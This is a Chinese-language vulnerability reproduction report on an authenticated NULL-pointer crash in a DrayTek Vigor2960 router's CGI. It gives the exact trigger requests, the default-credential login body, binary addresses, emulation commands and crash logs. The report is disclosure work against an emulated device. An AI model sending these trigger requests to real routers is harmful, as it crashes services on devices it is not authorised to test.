# VULN-doubf-null-deref —— DrayTek Vigor2960 1.5.1.7 认证后 `action=doubf` 对 NULL 调 `strtok` 触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=doubf` 处理（handler vaddr 0x2d88c / file offset 0x2588c）。action 分发器（0x2abf4）先调该 action 的 content-type 函数 0x12c64（打印 `Content-type: text/plain` 后 `mov r0,#0; bl fflush`），把返回值 r0 = 0 传给 handler；handler `mov r5, r0`（0x2d898）后直接 `strtok(r5, " ")`（0x2d920，`strtok@plt` 0xa884）
- 触发机理：`doubf` 设计上由 `commandTable` handler（0x2e2d4）带着拼好的命令行调用；从 action 分发器直接调用时入参为 NULL，glibc `strtok(NULL, " ")` 用上次保存的指针（无 → NULL）并解引用，`mainfunction.cgi` 子进程 SIGSEGV
- 可观察现象（对照 → 触发）：
  - 对照：同会话 `action=get_validation_code` → HTTP 200，正文 `disable`（7 字节，验证码状态串），日志 `signal 11` 行计数不变
  - 触发：带会话 `action=doubf&rtick=…` → HTTP 200 空 body，且日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 一行（10 → 11）
  - 重复：再发一次 → 再新增一条（11 → 12），可重复
  - 上下文：同一 body 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, …}}`，不崩溃（10 → 10）
  - 崩溃后 lighttpd 存活：`GET /mobile/index.html` → HTTP 200，9776 字节
- 证据（本目录）：
  - `evidence/VULN-doubf-null-deref.pcap` —— 91 帧真实 dumpcap 抓包（sha256 `495b65b2051f915de052a204cc9e040b3a2f9947555652caeea05078d248e440`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-doubf-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**任意已登录会话**（权限门 `bl 0x1e0d4` 只要求 level > 0；本 PoC 用管理员 `admin/admin`，固件出厂默认口令，仅本地仿真环境使用）；无会话会被 `status -10` 拦在 handler 之前（不崩溃）
- 崩溃判据是**容器内 vendor lighttpd 日志的 `signal 11` 行增量**（`docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`；容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）。计数起点非 0，PoC 只用**增量**
- `doubf` 不接受任何请求参数，HTTP 响应在对照与触发、上下文之间只有空 body / `status -10` 的区别；本次的差异证据是日志增量（触发、重复两次都新增）与对照组不新增的对比
- 只崩 CGI 子进程（每请求一个 fork），lighttpd 主进程存活；未做连续发包的 DoS 评估
- 崩溃点静态定位在 0x2d920 的 `strtok(NULL, " ")`，本次**未做 gdb 回溯**验证到指令级
- handler 内其他 sink（`system("%s \"%s\" \"%s\" \"%s\"")` 0x2db24、`ipset -D guest_grp_%s %s` 0x2dc10）**未触发**：入参来自解析后的命令 token / `/var/ubf_record` / REMOTE_ADDR，不是请求参数，容器内也没有 `/var/ubf_record`
- 明确规定不覆盖：真机；WAN 侧暴露；低权限账号（operator/user）会话下是否同样触发（未建低权限账号）

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器 lighttpd 日志在 `/fw/tmp/log/lighttpd/lighttpd.out`（entrypoint 把 `chroot ... lighttpd -D` 的 stderr 重定向到此文件），PoC 通过本机 `docker exec` 读取
- 与真实设备的差异：qemu-user 仿真（日志前缀是 qemu 的 `qemu: uncaught target signal 11`）、无内核模块

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-doubf-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-doubf-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `VIGOR_CONTAINER=vigor2960-rv2`、`--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target`、`--capture-port` 与 `VIGOR_CONTAINER` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-doubf-null-deref.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。PoC 依赖本机 `docker exec` 读容器 lighttpd 日志作为崩溃判据；拿不到日志时 PoC 报 UNVERIFIED，不伪装成功。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-doubf-null-deref.pcap`，91 帧，13 kB，sha256 `495b65b2051f915de052a204cc9e040b3a2f9947555652caeea05078d248e440`
- 本次运行 nonce：`RV-6ef50147a4917962cf5cbf64`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 6 次，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T03:55:22Z`，stopped_at=`2026-12-22T03:55:28Z`，tag=`rv-VULN-doubf-null-deref-1797911722-2398530`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-6ef50147a4917962cf5cbf64`
- `MANIFEST.json` verified_at：`2026-12-22T03:55:29Z`
- 复核：`capinfos evidence/VULN-doubf-null-deref.pcap`；`grep -a 'RV-6ef50147a4917962cf5cbf64' evidence/VULN-doubf-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，6 个 POST，6 个响应全为 200）：

| 请求帧 | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 | `action=get_validation_code&rtick=…`（46 B，带会话，**对照**） | 42 | 200，7 B（`disable`） |
| 53 | `action=doubf&rtick=…`（32 B，**无**会话 Cookie，**上下文**） | 59 | 200，`{"response": {"status": -10, …}}` |
| 69 | `action=doubf&rtick=…`（32 B，带会话，**触发**） | 73 | 200，空 body → CGI 崩溃 |
| 83 | `action=doubf&rtick=…`（32 B，带会话，**重复触发**） | 87 | 200，空 body → CGI 崩溃 |

（PoC 在最后还发了一次 `GET /mobile/index.html` 作存活检查，实测 HTTP 200 / 9776 字节；该 GET 未落在本次抓包的帧里。）

### 5.2 关键响应 / 日志

- 对照（带会话 `action=get_validation_code`）：HTTP 200，正文 `disable`（7 字节）；`signal 11` 行计数 10 → 10（无新增）
- 上下文（`action=doubf` 不带会话）：HTTP 200，`{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`；计数 10 → 10
- 触发（带会话 `action=doubf`）：HTTP 200，body 0 字节；计数 10 → 11
- 重复触发：HTTP 200，body 0 字节；计数 11 → 12
- 本次运行（抓包 03:55:22Z–03:55:28Z）之后容器 lighttpd 日志第 75–82 行原文摘录（`docker exec vigor2960-rv2 cat /fw/tmp/log/lighttpd/lighttpd.out`）：

```
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-22 03:55:19: (mod_cgi.c.601) cgi died, pid: 5451 
2026-12-22 03:55:19: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11 
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-22 03:55:27: (mod_cgi.c.601) cgi died, pid: 5719 
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-22 03:55:28: (mod_cgi.c.601) cgi died, pid: 5730 
```

（第 75–78 行是本次 `repro-verify.sh` 之前自测的两次触发；第 79–80 行与第 81–82 行分别是本次的触发与重复触发，时间戳 03:55:27 / 03:55:28 与抓包窗口一致。计数起点 10 是同一容器里此前其他验证留下的记录，判据只用增量。）
- 崩溃后 `GET /mobile/index.html` → HTTP 200，9776 字节，确认 lighttpd 主进程存活
- 三组请求的差异只在「是否带会话」与「action 是否为 doubf」：只有「带会话 + action=doubf」新增 SIGSEGV

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | 带会话 `action=get_validation_code` | 200 有正文，无新崩溃 | 200，7 B（`disable`）；计数 10→10 |
| 上下文 | `action=doubf`，无会话 Cookie | `status -10`，无崩溃 | 200，`status -10`；计数 10→10 |
| 触发 | 带会话 `action=doubf&rtick=…` | 崩溃 + 日志新增 `signal 11` | 200/0 B；计数 10→11 |
| 重复 | 再发同一条触发请求 | 再次崩溃 | 200/0 B；计数 11→12 |
| 存活 | 触发后 `GET /mobile/index.html` | 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位到指令级；0x2d920 的 `strtok(NULL, " ")` 是 hunt 阶段的静态结论
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 未建低权限（operator / user）账号去验证「任意已登录会话即可触发」这一权限范围；本次用的是管理员会话
- 容器日志已含此前调试请求的崩溃记录（计数起点 10），判据用**增量**而非绝对计数
- handler 内的其他 sink（0x2db24、0x2dc10）未触发、未验证；未验证连续发包对 lighttpd 整体的影响
- `evidence/VULN-doubf-null-deref.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt4/hunt/findings/VULN-doubf-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `doubf` vaddr 0x2d88c（file offset 0x2588c）、`mov r5,r0` 0x2d898、`strtok` 调用 0x2d918/0x2d920（`strtok@plt` 0xa884）、content-type 函数 0x12c64、action 分发 0x2abf4、权限门 0x1e0d4、其他 sink 0x2db24 / 0x2dc10、commandTable 调用点 0x2e2d4
- CWE-476: NULL Pointer Dereference
- 同类先例（同一固件的其他 action 空指针崩溃）：`REPORT-VULN-ddnstodefault-null-deref.md`、`REPORT-VULN-login-nullptr-crash.md`
